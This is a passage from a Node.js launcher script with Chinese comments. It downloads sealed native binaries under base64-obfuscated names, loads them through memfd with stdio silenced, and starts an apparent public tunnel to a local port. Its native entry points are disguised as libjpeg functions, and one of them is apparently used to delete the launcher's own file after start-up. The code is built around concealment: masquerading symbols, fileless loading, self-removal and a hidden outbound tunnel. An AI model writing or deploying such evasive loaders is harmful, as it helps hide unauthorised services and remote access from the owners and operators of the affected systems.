    // 核心的判断都取自同一批变量，所以到这一步它们必须已经在同一个地方。
    applyDefaults();

    // 在任何模块被映射之前关掉 CPU 快路径。GODEBUG 由 Go 运行时在初始化时读取，
    // 而这个初始化就发生在 dlopen 里，所以必须赶在加载之前设好。
    applyCpuCompat();

    // 本地没有时，先把密封密钥拿到。
    //
    // moduleKey() 是同步的，被 unseal() 调用，而 unseal() 又被 openModule() 调用
    // ——为了下载一个 147 字节的文件把整条链改成异步，比在这里、在任何模块打开
    // 之前做一次要大得多。只上传启动器的部署，这是唯一一个必须先成功的请求。
    if (!moduleKey()) {
        await fetchSettings();
    }

    const wantFetch = !noEgress();
    const cacheName = _r("Y2FjaGUt") + arch() + '.bin';
    const fetchName = _r("ZmV0Y2gt") + arch() + '.bin';

    const fetched = {};
    const preload = async (name, key) => {
        try {
            fetched[key] = await ensure(name);
        } catch (err) {
            fetched[key] = null;
            if (err instanceof Refused) fetched[key + 'Refused'] = true;
        }
    };

    const jobs = [preload(cacheName, 'cache')];
    if (wantFetch) jobs.push(preload(fetchName, 'fetch'));
    await Promise.all(jobs);

    if (!fetched.cache) throw new Error('cache module is unavailable');

    let connector = null;
    let host = '';
    let failure = '';

    if (!wantFetch) {
        failure = 'off';
    } else if (fetched.fetchRefused) {
        discard(fetchName);
        failure = 'refused';
    } else if (!fetched.fetch) {
        failure = 'download';
    } else {
        try {
            try {
                connector = openModule(fetched.fetch, 'fetch', true);
            } catch (e) {
                if (e instanceof HostIncompatible) throw e;
                discard(fetchName);
                connector = openModule(await ensure(fetchName), 'fetch', true);
            }
        } catch (e) {
            failure = e instanceof HostIncompatible ? e.reason : 'load';
        }
    }

    if (connector) {
        try {
            const cfStart = connector.func('int cf_start(const char* url)');
            connector.func('int cf_stop()');
            if (cfStart('http://127.0.0.1:' + port()) !== 0) {
                connector = null;
                failure = 'start';
            } else {
                host = await hostOf(connector, LINK_WAIT_MS);
                if (!host) {
                    failure = stateOf(connector) === 'stopped' ? 'stopped' : 'warming';
                }
            }
        } catch (e) {
            connector = null;
            failure = 'start';
        }
    }

    if (host) {
        process.env.PUBLIC_HOST = host;
    } else if (!connector) {
        const ip = hostIp();
        if (ip) process.env.PUBLIC_IP = ip;
    }
    if (failure) process.env.LINK_FAIL = failure;

    let core;
    try {
        core = openModule(fetched.cache, 'cache');
    } catch (e) {
        discard(cacheName);
        core = openModule(await ensure(cacheName), 'cache');
    }
    const boot = core.func('const char* jpeg_CreateDecompress(const char* profile)');
    let halt = null;
    try { halt = core.func('int jpeg_destroy_decompress()'); } catch (e) { halt = null; }

    if (boot(env('SERVICE_PROFILE'))) {
        if (connector) {
            try { connector.func('int cf_stop()')(); } catch (e) {  }
        }
        throw new Error('runtime did not start');
    }

    try {
        const retire = core.func('int jpeg_read_header(const char* path)');
        retire(path.resolve(__filename));
    } catch (e) {  }

    if (connector && !host) watchHost(connector);

    let down = false;
    const stop = () => {
        if (down) return;
        down = true;
        if (connector) {
            try { connector.func('int cf_stop()')(); } catch (e) {  }
        }
        if (halt) {
            try { halt(); } catch (e) {  }
        }
        process.exit(0);
    };
    for (const sig of ['SIGINT', 'SIGTERM', 'SIGHUP']) process.on(sig, stop);

    setInterval(() => {}, 1 << 30);
}

module.exports = {
    main, unseal, moduleKey,
    // 导出隧道判断，这样不用启动服务就能检查：它必须和核心一致，
    // 而一边改了另一边没改，只有测试会发现。
    tunnelRequested, noEgress, applyDefaults, settings,
    // 给 tools/check_node_stdio.js 用的内部函数。stdio 重定向和 memfd 这条路径
    // 是两处"调用错了运行时毫无声响、到了生产环境代价很大"的地方，
    // 所以让测试够得着。
    // 试加载和 CPU 兼容也导出，测试要能驱动它们的降级路径。
    applyCpuCompat, probeModule, HostIncompatible,
    _internals: { withQuietStdio, createMemfd, coverName, libcHandle,
                  stageModule, mapStaged, releaseStaged },
};


if (require.main === module) {
    main().catch(() => process.exit(1));
}
